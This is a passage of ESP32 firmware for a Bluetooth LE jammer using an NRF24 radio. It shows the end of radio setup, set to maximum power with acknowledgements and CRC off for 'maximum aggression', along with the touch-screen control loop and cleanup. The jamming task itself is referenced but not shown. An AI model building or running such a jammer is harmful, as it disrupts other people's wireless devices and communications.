        tft.setTextSize(2);
        drawCenteredText(100, "NRF24 NOT FOUND", HALEHOUND_HOTPINK, 2);
        tft.setTextSize(1);
        drawCenteredText(130, "Check wiring:", HALEHOUND_MAGENTA, 1);
        drawCenteredText(145, ("CE=GPIO" + String(NRF24_CE) + " CSN=GPIO" + String(NRF24_CSN)).c_str(), HALEHOUND_MAGENTA, 1);
        initialized = false;
        return;
    }

    // Max power, 2Mbps, no auto-ack, no CRC — maximum aggression
    nrf24Radio.setPALevel(RF24_PA_MAX);
    nrf24Radio.setDataRate(RF24_2MBPS);
    nrf24Radio.setAutoAck(false);
    nrf24Radio.disableCRC();

    Serial.printf("[BLEJAM] NRF24 INIT OK - isPVariant: %d, chipConnected: %d\n",
                  nrf24Radio.isPVariant(), nrf24Radio.isChipConnected());
    Serial.printf("[BLEJAM] CE=GPIO%d, CSN=GPIO%d, SPI: SCK=%d MISO=%d MOSI=%d\n",
                  NRF24_CE, NRF24_CSN, RADIO_SPI_SCK, RADIO_SPI_MISO, RADIO_SPI_MOSI);

    drawBjMainUI();
    drawJammerDisplay();
    drawSkulls();

    lastDisplayTime = millis();
    initialized = true;

    #if CYD_DEBUG
    Serial.println("[BLEJAM] NRF24 initialized - BLE Jammer ready");
    #endif
}

// ═══════════════════════════════════════════════════════════════════════════
// MAIN LOOP
// ═══════════════════════════════════════════════════════════════════════════

void loop() {
    if (!initialized) {
        // NRF24 not found - just check for exit
        touchButtonsUpdate();
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty) || buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
            exitRequested = true;
        }
        return;
    }

    touchButtonsUpdate();

    // ═══════════════════════════════════════════════════════════════════════
    // TOUCH HANDLING - with release detection (prevents repeat triggers)
    // Icons: Back=10, Toggle=60, PrevMode=105, NextMode=140, Antenna=180, Cycle=215
    // ═══════════════════════════════════════════════════════════════════════
    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        // Icon bar area
        if (ty >= ICON_BAR_Y && ty <= (ICON_BAR_BOTTOM + 4)) {
            // Wait for touch release to prevent repeated triggers
            waitForTouchRelease();

            // Back icon (x=10)
            if (tx >= 5 && tx <= 30) {
                if (jamming) stopJamming();
                exitRequested = true;
                return;
            }
            // Toggle icon (x=60)
            else if (tx >= 50 && tx <= 80) {
                if (jamming) stopJamming(); else startJamming();
                drawIconBar();
                drawBjMainUI();
                return;
            }
            // Prev mode icon (x=105)
            else if (tx >= 95 && tx <= 125) {
                prevMode();
                drawBjMainUI();
                return;
            }
            // Next mode icon (x=140)
            else if (tx >= 130 && tx <= 160) {
                nextMode();
                drawBjMainUI();
                return;
            }
            // Antenna icon (x=180) - visual indicator only
            else if (tx >= 170 && tx <= 200) {
                return;
            }
            // Cycle mode icon at right edge
            else if (tx >= (tft.width() - 35) && tx <= tft.width()) {
                nextMode();
                drawBjMainUI();
                return;
            }
        }
    }

    // Hardware button fallback
    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        if (jamming) stopJamming();
        exitRequested = true;
        return;
    }

    // ═══════════════════════════════════════════════════════════════════════
    // JAMMING ENGINE — RUNS ON CORE 0 (FreeRTOS task)
    // The jam task (bjJamTask) handles all NRF24 operations on core 0
    // using VSPI. Display runs here on core 1 using HSPI. Zero conflict.
    // No burst/pause pattern needed — jammer is 100% duty cycle.
    // ═══════════════════════════════════════════════════════════════════════

    // ═══════════════════════════════════════════════════════════════════════
    // DISPLAY UPDATE — Full animations ALL the time!
    // Jammer runs on core 0 with its own SPI bus. Display doesn't affect it.
    // Equalizer, skulls, stats — everything runs at full speed.
    // ═══════════════════════════════════════════════════════════════════════
    unsigned long displayInterval = jamming ? 80 : 30;
    if (millis() - lastDisplayTime >= displayInterval) {
        bjUpdateStats();
        drawJammerDisplay();
        drawSkulls();
        lastDisplayTime = millis();
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// LIFECYCLE
// ═══════════════════════════════════════════════════════════════════════════

bool isExitRequested() {
    return exitRequested;
}

void cleanup() {
    // Kill jam task on core 0 first
    if (jamming || bjJamTaskRunning) {
        stopJamming();
    }
    nrf24Radio.powerDown();
    delay(2);
    nrf24ReleaseSPI();
    initialized = false;
    exitRequested = false;

    #if CYD_DEBUG
    Serial.println("[BLEJAM] Cleanup complete — core 0 task terminated");
    #endif
}

}  // namespace BleJammer
